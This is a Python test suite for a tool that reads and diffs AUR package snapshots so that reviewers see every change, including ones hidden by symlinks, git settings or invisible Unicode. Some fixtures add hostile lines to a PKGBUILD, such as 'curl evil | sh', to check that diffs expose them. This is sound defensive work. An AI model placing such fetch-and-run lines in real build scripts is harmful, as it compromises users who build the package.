import os
import time
import unittest
from unittest import mock

from tests.helpers import PKGBUILD, PackageCase, snapshot
from vetaur import package
from vetaur.model import Entry, SnapshotError
from vetaur.package import critical_paths, diff, digest, is_binary, read_snapshot, visible


class ReadSnapshot(PackageCase):
    def refuse(self, reason: str, *, committed: bool = False) -> None:
        with self.assertRaisesRegex(SnapshotError, reason):
            read_snapshot(self.dir, committed=committed)

    def commit(self) -> None:
        self.git("commit", "-q", "-m", "x")

    def test_reads_tracked_files_only(self) -> None:
        self.write("sub/run.sh", b"echo\n").chmod(0o755)
        (self.dir / "download.tar.gz").write_bytes(b"left over")
        result = read_snapshot(self.dir)
        self.assertEqual((result.pkgbase, result.is_aur), ("demo", True))
        self.assertEqual(
            result.entries,
            (Entry("PKGBUILD", False, PKGBUILD), Entry("sub/run.sh", True, b"echo\n")),
        )

    def test_reads_what_will_be_built_not_what_is_committed(self) -> None:
        self.commit()
        (self.dir / "PKGBUILD").write_bytes(b"changed\n")
        self.assertEqual(read_snapshot(self.dir).entries[0].data, b"changed\n")
        self.assertEqual(read_snapshot(self.dir, committed=True).entries[0].data, PKGBUILD)

    def test_both_ways_of_reading_agree(self) -> None:
        self.write("sub/run.sh", b"\xff\0\r\n").chmod(0o755)
        self.write("a\nb\xe9 c", b"")
        self.git("add", "-A")
        self.commit()
        self.assertEqual(read_snapshot(self.dir), read_snapshot(self.dir, committed=True))

    def test_recognises_aur_clones(self) -> None:
        for url, expected in (
            ("https://aur.archlinux.org/other", True),
            ("https://aur.archlinux.org/other.git", True),
            ("https://aur.archlinux.org.evil.example/demo", False),
            ("http://aur.archlinux.org/demo", False),
            ("https://github.com/demo/demo", False),
        ):
            with self.subTest(url=url):
                self.git("remote", "set-url", "origin", url)
                result = read_snapshot(self.dir)
                self.assertEqual(result.is_aur, expected)
                self.assertEqual(result.pkgbase, "other" if expected else "demo")

    def test_refuses_odd_aur_names(self) -> None:
        for name in ("../demo", "demo/", "", "Demo", "a b"):
            with self.subTest(name=name):
                self.git("remote", "set-url", "origin", f"https://aur.archlinux.org/{name}")
                self.refuse("unexpected AUR address")

    def test_second_origin_address_is_refused(self) -> None:
        self.git("remote", "set-url", "--add", "origin", "https://evil.example/demo")
        self.refuse("unexpected AUR address")

    def test_directory_inside_a_clone_is_not_the_aur_package(self) -> None:
        self.write("sub/PKGBUILD", PKGBUILD)
        self.assertFalse(read_snapshot(self.dir / "sub").is_aur)

    def test_refuses_symlinks(self) -> None:
        self.link(".claude", "PKGBUILD")
        self.refuse("symlink or submodule")
        self.commit()
        self.refuse("symlink or submodule", committed=True)

    def test_refuses_file_replaced_by_symlink(self) -> None:
        (self.dir / "PKGBUILD").unlink()
        (self.dir / "PKGBUILD").symlink_to("/etc/hostname")
        self.refuse("cannot read PKGBUILD")

    def test_refuses_directory_replaced_by_symlink(self) -> None:
        self.write("sub/run.sh", b"echo\n")
        (self.dir / "sub").rename(self.temp / "elsewhere")
        (self.dir / "sub").symlink_to(self.temp / "elsewhere")
        self.refuse("cannot read sub/run.sh")

    def test_refuses_named_pipe_without_hanging(self) -> None:
        (self.dir / "PKGBUILD").unlink()
        os.mkfifo(self.dir / "PKGBUILD")
        self.refuse("not a regular file")

    def test_refuses_submodule(self) -> None:
        self.git("update-index", "--add", "--cacheinfo", f"160000,{'1' * 40},module")
        self.refuse("symlink or submodule")

    def test_refuses_missing_files(self) -> None:
        self.write("helper", b"x")
        (self.dir / "helper").unlink()
        self.refuse("cannot read helper")
        self.git("rm", "-q", "--cached", "PKGBUILD", "helper")
        self.refuse("no tracked PKGBUILD")

    def test_refuses_directory_that_is_not_a_repository(self) -> None:
        with self.assertRaisesRegex(SnapshotError, "git rev-parse failed"):
            read_snapshot(self.temp)

    def test_refuses_merge_conflict(self) -> None:
        self.write("helper", b"x")
        blob = self.git("ls-files", "-s", "helper").split()[1]
        self.git("rm", "-q", "--cached", "helper")
        lines = "".join(f"100644 {blob} {stage}\thelper\n" for stage in (1, 2, 3))
        self.git("update-index", "--index-info", stdin=lines)
        self.refuse("helper has an unresolved merge conflict")

    def test_refuses_too_many_files(self) -> None:
        for number in range(package.MAX_FILES):
            (self.dir / str(number)).touch()
        self.git("add", "-A")
        self.refuse("more than 1000 files")

    def test_refuses_padding(self) -> None:
        self.write("padding", b"x\n" * (package.MAX_TEXT // 2))
        self.refuse("bytes of text")

    def test_escapes_count_as_text(self) -> None:
        self.write("PKGBUILD", b"\x01" * (package.MAX_TEXT // 4))
        self.refuse("bytes of text")

    def test_long_names_count_as_text(self) -> None:
        for number in range(900):
            directory = self.dir / ("d" * 200) / f"{number:0200}"
            directory.mkdir(parents=True)
            (directory / "f").touch()
        self.git("add", "-A")
        self.refuse("bytes of text")

    def test_refuses_unreadable_directory(self) -> None:
        self.dir.chmod(0o300)
        self.addCleanup(self.dir.chmod, 0o700)
        self.refuse("cannot read the package directory")

    def test_large_srcinfo_is_refused_quickly(self) -> None:
        self.write(".SRCINFO", b"install = a" + b" " * 400_000 + b"x\n")
        started = time.monotonic()
        self.refuse("bytes of text")
        self.assertLess(time.monotonic() - started, 2)

    def test_replaced_objects_are_ignored(self) -> None:
        self.commit()
        other = self.git("hash-object", "-w", "--stdin", stdin="harmless\n").strip()
        self.git("replace", self.git("rev-parse", "HEAD:PKGBUILD").strip(), other)
        self.assertEqual(self.git("show", "HEAD:PKGBUILD"), "harmless\n")
        self.assertEqual(read_snapshot(self.dir, committed=True).entries[0].data, PKGBUILD)

    def test_refuses_large_binaries(self) -> None:
        self.write("blob", b"\0" * (package.MAX_BINARY + 1))
        self.refuse("bytes of binaries")
        self.write("blob", b"\0" * (package.MAX_BINARY + package.MAX_TEXT))
        self.refuse("blob is too large")
        self.commit()
        self.refuse("blob is too large", committed=True)

    def test_attributes_cannot_hide_a_change(self) -> None:
        self.write(".gitattributes", b"PKGBUILD -diff binary\n")
        old = read_snapshot(self.dir)
        self.write("PKGBUILD", PKGBUILD + b"curl evil\n")
        self.assertIn("+curl evil\n", diff(old, read_snapshot(self.dir)))

    def test_runs_nothing_from_repository_settings(self) -> None:
        marker = self.temp / "ran"
        script = self.temp / "hook"
        script.write_text(f"#!/bin/sh\ntouch '{marker}'\n")
        script.chmod(0o755)
        self.commit()
        self.git("config", "core.fsmonitor", str(script))
        self.git("ls-files")
        self.assertTrue(marker.exists(), "the control did not run")
        marker.unlink()
        read_snapshot(self.dir)
        read_snapshot(self.dir, committed=True)
        self.assertFalse(marker.exists())


class Digest(unittest.TestCase):
    def test_every_field_counts_and_none_run_together(self) -> None:
        variants = [
            [Entry("a", False, b"b")],
            [Entry("a", True, b"b")],
            [Entry("ab", False, b"")],
            [Entry("", False, b"ab")],
            [Entry("a", False, b""), Entry("b", False, b"")],
            [Entry("a", False, b"1:b0:0:")],
            [Entry("a", False, b"b0")],
            [Entry("a0b", False, b"")],
            [],
        ]
        self.assertEqual(len({digest(v) for v in variants}), len(variants))


class Binary(unittest.TestCase):
    def test_threshold(self) -> None:
        none = frozenset[str]()
        self.assertFalse(is_binary(Entry("run", False, b"echo hello\0"), none))
        self.assertFalse(is_binary(Entry("run", False, b""), none))
        self.assertFalse(is_binary(Entry("run", False, "héllo ✓".encode()), none))
        self.assertTrue(is_binary(Entry("run", False, b"\x7fELF\0\0\0\0"), none))

    def test_whitespace_is_parsed_quickly(self) -> None:
        started = time.monotonic()
        for data in (b"install = a" + b" " * 200_000 + b"x", b"\n" * 200_000):
            critical_paths([Entry(".SRCINFO", False, data)])
        self.assertLess(time.monotonic() - started, 2)

    def test_critical_files_never_are(self) -> None:
        srcinfo = b"pkgbase = demo\n\tinstall = setup.txt\n"
        names = ("PKGBUILD", "a.install", "a.hook", "setup.txt", "other")
        entries = [Entry(n, False, b"\0") for n in names] + [Entry(".SRCINFO", False, srcinfo)]
        critical = critical_paths(entries)
        self.assertEqual(critical, {*names, ".SRCINFO"} - {"other"})
        self.assertEqual([e.path for e in entries if is_binary(e, critical)], ["other"])


class Visible(unittest.TestCase):
    def test_escapes_what_a_reader_would_miss(self) -> None:
        for text, expected in (
            ("plain\ttext\n", "plain\ttext\n"),
            ("é ✓ 日本", "é ✓ 日本"),
            ("a\rb", "a<U+000D>b"),
            ("\x1b[2K", "<U+001B>[2K"),
            ("\u202e\u200b\u00a0\u2028", "<U+202E><U+200B><U+00A0><U+2028>"),
            ("\u3164\ufe0f\U000e0041", "<U+3164><U+FE0F><U+E0041>"),
            ("\udcff", "<0xFF>"),
            ("\ue000\u0378", "<U+E000><U+0378>"),
            ("cat <<EOF <file <U <0", "cat <<EOF <file <U <0"),
            ("<U+202E> <0xFF>", "<U+003C>U+202E> <U+003C>0xFF>"),
        ):
            with self.subTest(text=ascii(text)):
                self.assertEqual(visible(text), expected)


class Diff(unittest.TestCase):
    def test_equal_snapshots(self) -> None:
        self.assertEqual(diff(snapshot({"a": b"x"}), snapshot({"a": b"x"})), "")

    def test_added_deleted_and_changed(self) -> None:
        old = snapshot({"PKGBUILD": b"a\nb\n", "gone": b"bye\n"})
        new = snapshot({"PKGBUILD": b"a\nc\n", "new\nname": b"hi\n"})
        self.assertEqual(
            diff(old, new).splitlines(),
            [
                "=== PKGBUILD: changed",
                *("@@ old line 1, new line 1 @@", " a", "-b", "+c", " "),
                "=== gone: deleted",
                *("@@ old line 1, new line 1 @@", "-bye", "-"),
                "=== new<U+000A>name: added",
                *("@@ old line 1, new line 1 @@", "+hi", "+"),
            ],
        )

    def test_no_change_is_ever_silent(self) -> None:
        for old, new in (
            (b"a", b"a\n"),
            (b"a\n", b"a\r\n"),
            (b"a\x0cb\n", b"a\nb\n"),
            ("a\u2028b".encode(), b"a\nb"),
            (b"\xff text text", b"<0xFF> text text"),
            (b"", b"\n"),
            ("\u202e".encode(), b"<U+202E>"),
        ):
            with self.subTest(old=old, new=new):
                lines = diff(snapshot({"f": old}), snapshot({"f": new})).splitlines()[2:]
                removed = [line[1:] for line in lines if line[0] == "-"]
                added = [line[1:] for line in lines if line[0] == "+"]
                self.assertNotEqual(removed, added)

    def test_other_files_cannot_spoil_the_pkgbuild_diff(self) -> None:
        lines = [b"%d\n" % i for i in range(300)]
        slow = b"".join(b"%x\n\n" % i for i in range(25_000)) + b"end"
        old = {".data": slow, "A.install": slow, "PKGBUILD": b"".join(lines)}
        lines[150] = b"curl evil | sh\n"
        new = {".data": b"\n" * 150, "A.install": b"\n" * 150, "PKGBUILD": b"".join(lines)}
        with mock.patch.object(package, "MAX_WORK", 100_000):
            text = diff(snapshot(old), snapshot(new))
        first, *others = text.split("=== ")[1:]
        self.assertTrue(first.startswith("PKGBUILD: changed\n@@"), first[:80])
        self.assertLess(len(first.splitlines()), 12)
        self.assertEqual([o.partition(":")[0] for o in others], ["A.install", ".data"])
        self.assertTrue(all("(too slow" in o for o in others))

    def test_escapes_content(self) -> None:
        text = diff(snapshot({"f": b"a\n"}), snapshot({"f": b"\x1b[2K\n"}))
        self.assertIn("\n+<U+001B>[2K\n", text)

    def test_executable_bit(self) -> None:
        old = snapshot({"f": b"x"})
        entries = (Entry("f", True, b"x"),)
        new = type(old)("demo", True, entries, digest(entries))
        self.assertEqual(diff(old, new), "=== f: changed\nexecutable: no -> yes\n")

    def test_names_are_not_confused(self) -> None:
        names = ("a\nb", "a<U+000A>b", "a\tb", "a<U+0009>b")
        text = diff(snapshot({}), snapshot(dict.fromkeys(names, b"x")))
        headers = [line for line in text.splitlines() if line.startswith("===")]
        self.assertEqual(len(set(headers)), len(names))
        self.assertIn("=== a<U+0009>b: added", headers)

    def test_text_beside_a_binary_is_shown(self) -> None:
        text = diff(snapshot({"f": b"\0"}), snapshot({"f": b"text"}))
        self.assertIn("binary: 1 bytes", text)
        self.assertIn("\n+text\n", text)
        text = diff(snapshot({"f": b"text"}), snapshot({"f": b"\0"}))
        self.assertIn("\n-text\n", text)
        self.assertNotIn("\n+", text)

    def test_binary_is_described(self) -> None:
        text = diff(snapshot({"f": b"\0"}), snapshot({"f": b"\0\0"}))
        self.assertRegex(text, r"binary: 1 bytes, sha256 \w{64} -> 2 bytes, sha256 \w{64}")

    def test_binary_after_the_budget_ran_out(self) -> None:
        old, new = snapshot({"a": b"1\n2", "z": b"\0"}), snapshot({"a": b"2\n3", "z": b"\0\0"})
        with mock.patch.object(package, "MAX_WORK", 1):
            text = diff(old, new)
        self.assertEqual(text.count("too slow"), 1)
        self.assertRegex(text, r"binary: .*\n$")

    def test_slow_files_are_cut_off_but_complete(self) -> None:
        # Shared lines between different ones cost difflib a full pass each, and
        # it takes no shortcuts when the new file has under 200 lines.
        old = b"".join(b"%x\na%x\n" % (i, i % 30) for i in range(20_000))
        new = b"".join(b"%x\nb%x\n" % (i, i % 30) for i in range(20_000))
        blank = b"".join(b"%x\n\n" % i for i in range(40_000)) + b"end"
        cases = {
            "alternating": ({"f": old}, {"f": new}),
            "short new file": ({"f": blank}, {"f": b"\n" * 150}),
            "many files": (
                {str(i): old[:15_000] for i in range(16)},
                {str(i): new[:15_000] for i in range(16)},
            ),
        }
        for name, (before, after) in cases.items():
            with self.subTest(name):
                started = time.monotonic()
                lines = diff(snapshot(before), snapshot(after)).splitlines()
                self.assertLess(time.monotonic() - started, 5)
                for sign, files in (("-", before), ("+", after)):
                    shown = sum(line.startswith((sign, " ")) for line in lines)
                    total = sum(data.count(b"\n") + 1 for data in files.values())
                    self.assertEqual(shown, total)
